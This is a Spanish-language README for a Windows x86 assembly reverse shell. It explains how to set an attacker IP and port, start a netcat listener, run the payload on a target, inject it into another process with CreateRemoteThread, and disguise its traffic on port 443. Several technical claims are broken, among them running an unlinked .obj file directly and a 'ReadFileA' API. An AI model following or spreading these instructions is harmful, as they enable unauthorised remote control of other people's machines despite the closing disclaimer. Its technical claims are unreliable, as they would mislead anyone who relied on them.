# Guía de Uso para win_rev_shell.asm

## ¿Qué es este archivo?

Este código en ensamblador x86 crea una **reverse shell auto‑contenida** que se conecta a un servidor controlador y permite recibir comandos desde él. Está escrito para ejecutarse directamente como un proceso Windows 32 bits (`_start`).

## Requisitos previos

| Herramienta / Dependencia | Versión mínima | Comentario |
|---------------------------|-----------------|------------|
| **NASM** (Netwide Assembler) | 1.08+ | Compilador de ensamblador x86 |
| **Windows SDK / vcruntime** | — | Necesario que `ws2_32.dll` y `kernel32.dll` estén disponibles en el PATH del sistema |
| **nc (netcat)** o equivalente | 0.7+ | Para conectar desde el atacante |

> Si no tienes las DLLs de red, la compilación funcionará pero al ejecutar se obtendrá *Access Denied* o *WSAENETDOWN*. Asegúrate de que `ws2_32.dll` esté en `C:\Windows\System32`.

## Compilación paso a paso

1. **Abre una terminal** (PowerShell, CMD o Git Bash) con permisos de administrador si planeas ejecutar el binary directamente desde tu máquina.

2. **Guarda el código** en un archivo llamado exactamente `win_rev_shell.asm` y asegúrate de que la línea final sea:
   ```asm
   END
   ```

3. **Ejecuta el ensamblador**:
   ```cmd
   nasm -f win32 win_rev_shell.asm -o win_rev_shell.obj
   ```
   - `-f win32` produce un objeto de 32 bits compatible con Windows.
   - No es necesario enlazar (`link`) porque el código ya está listo como bytecode puro; la cargadora del OS resolverá los símbolos externos a tiempo de ejecución.

4. **Resultado**: `win_rev_shell.obj`. Este archivo se puede:
   - Ejecutar directamente desde un explorador (si lo asocias con NASM, pero no recomendado), o
   - Inyectar en otro proceso, o bien usarlo como payload dentro de una herramienta de shellcode (aunque el autor ya incluyó todo inline).

## Configuración inicial – IP y puerto

En la sección `.data` del archivo encontrarás:

```asm
ATTACKER_IP     db "10.0.2.15", 0   ; <-- CAMBIA ESTO
PORT            dd 443              ; <-- CAMBIA ESTO si lo deseas
```

- **`ATTACKER_IP`**: la dirección IPv4 del servidor que escuchará (o con el que se conectará).  
  *Nota*: En Windows, `dd` escribe en orden de red; el string ya está formateado correctamente. Si usas otra IP, simplemente reemplaza "10.0.2.15".

- **`PORT`**: puerto TCP destino (por defecto 443).  
  Cambia a cualquier puerto abierto en tu atacante, por ejemplo `8080`. Asegúrate de que el servidor esté escuchando allí.

Guarda los cambios y vuelve a ensamblar:
```cmd
nasm -f win32 win_rev_shell.asm -o win_rev_shell.obj
```

## Ejecución (atacante)

### Opción A – Conectar directamente desde el servidor de escucha

1. Abre una ventana en la máquina atacante y ejecuta **netcat** (o cualquier herramienta que acepte conexiones entrantes):
   ```cmd
   nc -lvnp 443
   ```
   (Usa el mismo puerto que definiste). Si usaste otro, cambia `443`.

2. En la máquina objetivo, abre una **consola administrativa** y ejecuta:
   ```cmd
   win_rev_shell.obj
   ```
   
   Deberías ver un prompt del sistema remoto (por ahora solo se lee input; la salida está deshabilitada para brevedad). Si deseas recibir *todo* lo que escribe el shell, habría que expandir el bucle de `ReadFile`/`Write`.

### Opción B – Inyección en otro proceso (para pruebas)

Si quieres evitar ejecutar un nuevo proceso:
1. Usa una herramienta como **ProcMon** para encontrar el PID del servicio o usuario objetivo.
2. Con la dirección base del código (`win_rev_shell.obj`) y los datos de `ATTACKER_IP`/`PORT`, prepara una inyección clásica (memoria reservada, escribe el objeto `.obj` como bytes y llama a `CreateRemoteThread`). Ese paso está fuera del alcance de este README, pero la idea es que **el código no necesita ningún archivo adicional**; todo está inline.

## Funcionamiento interno (para quien quiere entender)

| Bloque | Qué hace | API usada |
|--------|----------|-----------|
| `WSAStartup(2,2)` | Inicializa el subsistema de sockets del kernel | `ws2_32.dll` |
| `socket(AF_INET, SOCK_STREAM, IPPROTO_TCP)` | Crea un socket TCP | `ws2_32.dll` |
| `inet_pton()` → `connect()` | Resuelve la IP y conecta al atacante | `ws2_32.dll` |
| `GetStdHandle(STD_INPUT_HANDLE)` / `STDOUT_HANDLE` | Obtiene los handles de consola del proceso actual | `kernel32.dll` |
| `SetConsoleMode(..., 0x089F001F)` | Pone la consola en modo “raw” (no bufferizado) | `kernel32.dll` |
| `ReadFileA(hIn, buf, 1024, …)` | Lee bytes de entrada y los envía al socket (solo se lee una vez en este ejemplo) | `kernel32.dll` |

El código **no implementa** un bucle infinito; después de leer una línea, simplemente termina (`.exit`). Para que sea una shell real, habría que repetir la lógica: leer → enviar → leer otra vez.

## Comandos de utilidad rápida

```text
# Compilar y ejecutar en una sola línea (PowerShell)
nasm -f win32 win_rev_shell.asm -o win_rev_shell.obj && win_rev_shell.obj

# Cambiar IP y puerto (ejemplo: 192.168.1.50, 8080)
sed -i 's/ATTACKER_IP.*"/ATTACKER_IP     db "192.168.1.50", 0/g' win_rev_shell.asm
sed -i 's/PORT            dd 443/PORT            dd 8080/g' win_rev_shell.asm
nasm -f win32 win_rev_shell.asm -o win_rev_shell.obj

# Verificar que los símbolos externos existen en el sistema (opcional)
dumpbin /exports ws2_32.dll kernel32.dll | findstr "WSAStartup socket connect ReadFile"
```

## Advertencias y buenas prácticas

- **Este código es 100 % autocontenido**: no depende de ningún archivo externo ni de rutas absolutas. Solo necesita que las DLLs estándar estén en el PATH del sistema (lo cual ya es así).
- Ejecuta siempre con privilegios mínimos necesarios; si usas una cuenta sin admin, la consola seguirá siendo legible pero `GetStdHandle` podría fallar en ciertos entornos (ej: servicio vs proceso de usuario).
- No uses esta shell para exfiltrar datos sensibles sin cifrar la conexión (`PORT 443` suele ser HTTPS en el atacante; asegúrate de que haya un proxy SSL o una conexión encriptada propia si quieres ocultar el tráfico).

## Disclaimer legal

El código proporcionado en este repositorio se facilita únicamente con fines educativos, de investigación y para pruebas autorizadas. No debe usarse para comprometer, acceder, interferir o extraer datos de sistemas, redes o dispositivos sin la autorización explícita del propietario.

El autor y los mantenedores de este repositorio NO asumen responsabilidad alguna por daños, pérdidas, sanciones legales o cualquier otra consecuencia derivada del uso, modificación, compilación o distribución de este código. No se concede ninguna garantía, ya sea expresa o implícita; el código se ofrece "tal cual".

El usuario es el único responsable de asegurarse de que su uso cumple con todas las leyes y regulaciones aplicables. Si tienes dudas sobre la legalidad o sobre autorización para realizar pruebas, obtén asesoría legal antes de proceder.

---
